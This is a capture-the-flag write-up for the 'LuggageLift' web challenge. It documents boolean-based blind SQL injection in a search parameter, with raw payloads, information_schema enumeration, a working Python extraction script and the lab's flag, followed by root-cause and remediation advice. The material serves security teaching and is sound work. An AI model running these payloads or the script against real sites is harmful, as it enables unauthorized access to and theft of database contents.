# LuggageLift — CTF Write-up

![challenge](images/challenge.png)

## Challenge Summary

LuggageLift is a public storefront for unclaimed airport luggage.

The site lets users browse and search public lots such as headphones, cameras, jackets, wallets, and suitcases. The challenge description hinted that the office also kept back-office records in the same system that powered the public shop.

The important detail was that the storefront should only expose public lots, but the backend search logic still had access to internal database content.

The goal was to prove that an outside user could reach the sealed internal reference and extract it from the storefront.

## Initial Recon

![main page](images/main_page.png)

After opening the challenge site, I saw a normal shop-style interface with a search page and individual lot pages.

The main public routes were:

```text
/
/search
/lot/1
/lot/2
...
/lot/30
```

The search form sent a request like this:

```http
GET /search?q=hello&category=
```

Normal searches either returned matching public lots or a normal empty result message.

The interesting parameter was:

```text
q
```

This value was passed into the backend search query.

## SQL Injection Check

I first tested whether the search term affected the database query directly.

A normal search for a random word returned no lots:

```http
GET /search?q=hello&category=
```

Then I tested a quote-based payload:

```sql
' OR '1'='1
```

Encoded in the request, it looked like this:

```http
GET /search?q=%27%20OR%20%271%27=%271
```

This returned all public lots.

That confirmed SQL injection in the `q` parameter.

## Boolean SQL Injection

The application did not print SQL output directly in the response.

Instead, the search query appeared to return item IDs. The application then used those IDs to render lot cards.

This gave a useful boolean oracle:

```text
condition true  -> one lot card appears
condition false -> zero lots appear
```

For example, this payload tested whether the backend was MariaDB:

```sql
zz' UNION SELECT 1 WHERE @@version LIKE '%MariaDB%'-- 
```

Encoded request:

```http
GET /search?q=zz%27%20UNION%20SELECT%201%20WHERE%20@@version%20LIKE%20%27%25MariaDB%25%27--%20
```

The response showed one result:

```text
1 lot found
LL-3102
```

That meant the condition was true.

A false test such as PostgreSQL returned zero results:

```sql
zz' UNION SELECT 1 WHERE @@version LIKE '%PostgreSQL%'-- 
```

This confirmed that the bug was boolean-based blind SQL injection.

## Database Enumeration

Because direct output was not printed, I extracted data one character at a time using boolean checks.

First, I extracted the current database name:

```sql
SELECT DATABASE()
```

The result was:

```text
luggagelift
```

Next, I enumerated table names from `information_schema`:

```sql
SELECT GROUP_CONCAT(table_name ORDER BY table_name SEPARATOR ',')
FROM information_schema.tables
WHERE table_schema=DATABASE()
```

The result was:

```text
items,vault
```

The `items` table was the public storefront data. The interesting table was:

```text
vault
```

## Vault Table

I then enumerated the columns in the `vault` table:

```sql
SELECT GROUP_CONCAT(column_name ORDER BY ordinal_position SEPARATOR ',')
FROM information_schema.columns
WHERE table_schema=DATABASE()
AND table_name='vault'
```

The result was:

```text
id,secret
```

At this point, the sealed reference was likely stored in the `secret` column.

## Extracting the Secret

The final extraction targeted the `vault.secret` value:

```sql
SELECT GROUP_CONCAT(secret SEPARATOR ',')
FROM vault
```

Using the same boolean oracle, I extracted the value character by character.

The extracted secret was:

```text
WEBVERSE{956aa46348acf1925684f92071d6f51a}
```

The flag value changes for each deployed lab instance, so the exact value shown here may be different from the one returned by another deployment. The exploit path is the same.

## Automation Script

Using Burp Repeater for a few proof requests was useful, but manually extracting a blind SQL injection character by character would be too slow.

I used a small Python script to automate the boolean checks.

The script sends this style of payload:

```sql
zz' UNION SELECT 1 WHERE <condition>-- 
```

If the response contains a lot card, the condition is true. If no lot card appears, the condition is false.

```python
import requests
import urllib.parse

BASE = "https://<challenge-host>/search?q="
COOKIE = "cf_clearance=<value>; token=<value>"

session = requests.Session()
session.headers.update({
    "Cookie": COOKIE,
    "User-Agent": "Mozilla/5.0"
})

def is_true(condition):
    payload = f"zz' UNION SELECT 1 WHERE {condition}-- "
    url = BASE + urllib.parse.quote(payload, safe="")
    response = session.get(url, timeout=12)
    return 'class="lot-card"' in response.text

def extract(expr, max_len=200):
    output = ""

    for pos in range(1, max_len + 1):
        if is_true(f"LENGTH(({expr})) < {pos}"):
            break

        low, high = 32, 126

        while low < high:
            mid = (low + high) // 2
            condition = f"ASCII(SUBSTRING(({expr}),{pos},1))>{mid}"

            if is_true(condition):
                low = mid + 1
            else:
                high = mid

        output += chr(low)
        print(output, flush=True)

    return output

database = extract("SELECT DATABASE()")
print("database:", database)

tables = extract(
    "SELECT GROUP_CONCAT(table_name ORDER BY table_name SEPARATOR ',') "
    "FROM information_schema.tables "
    "WHERE table_schema=DATABASE()"
)
print("tables:", tables)

columns = extract(
    "SELECT GROUP_CONCAT(column_name ORDER BY ordinal_position SEPARATOR ',') "
    "FROM information_schema.columns "
    "WHERE table_schema=DATABASE() AND table_name='vault'"
)
print("vault columns:", columns)

secret = extract(
    "SELECT GROUP_CONCAT(secret SEPARATOR ',') "
    "FROM vault"
)
print("secret:", secret)
```

The useful output was:

```text
database: luggagelift
tables: items,vault
vault columns: id,secret
secret: WEBVERSE{956aa46348acf1925684f92071d6f51a}
```

## Flag

```text
WEBVERSE{956aa46348acf1925684f92071d6f51a}
```

## Root Cause

The backend used the public search parameter inside a SQL query without safely parameterizing it.

The vulnerable logic was probably similar to building a query with string concatenation:

```js
db.query(`SELECT id FROM items WHERE name LIKE '%${q}%'`)
```

Because the user-controlled `q` value was inserted into SQL, an attacker could break out of the search string and append SQL logic.

For example:

```sql
zz' UNION SELECT 1 WHERE @@version LIKE '%MariaDB%'-- 
```

would make the query return item ID `1` when the condition was true.

The application then rendered item `1`, giving a visible true or false signal.

## Impact

The vulnerability allowed access to internal database content through the public storefront.

Although the shop was intended to show only public lots from the `items` table, SQL injection allowed reading metadata from `information_schema` and discovering the hidden `vault` table.

From there, the sealed reference in `vault.secret` could be extracted.

In a real application, this could expose internal records, customer data, staff-only notes, credentials, operational data, or any other table reachable by the database user.

## Remediation

The application should not build SQL queries by concatenating user input.

Recommended fixes:

* Use parameterized queries or prepared statements
* Never insert `q` directly into SQL strings
* Validate and normalize search input on the server side
* Restrict the database user to only the tables required by the public storefront
* Keep back-office records in a separate database or schema with separate credentials
* Avoid exposing internal table metadata to the public application user
* Add tests for SQL injection payloads in search fields
* Log and alert on suspicious search patterns such as quotes, comments, and `UNION`

A safer pattern would be:

```js
db.query(
  "SELECT id FROM items WHERE name LIKE ?",
  [`%${q}%`]
)
```

The back-office data should also be separated from the public storefront permission boundary.

## Conclusion

LuggageLift trusted the public search input too much.

By injecting SQL into the `q` parameter, I could turn the search endpoint into a boolean oracle. The response did not print database output directly, but it rendered a lot card when the injected condition returned item ID `1`.

Using that true or false signal, I confirmed the backend was MariaDB/MySQL, extracted the database name, enumerated tables, found the hidden `vault` table, and read the `secret` column.

This exposed the sealed internal reference:

```text
WEBVERSE{956aa46348acf1925684f92071d6f51a}
```

This was a boolean-based blind SQL injection vulnerability leading to internal back-office data disclosure.
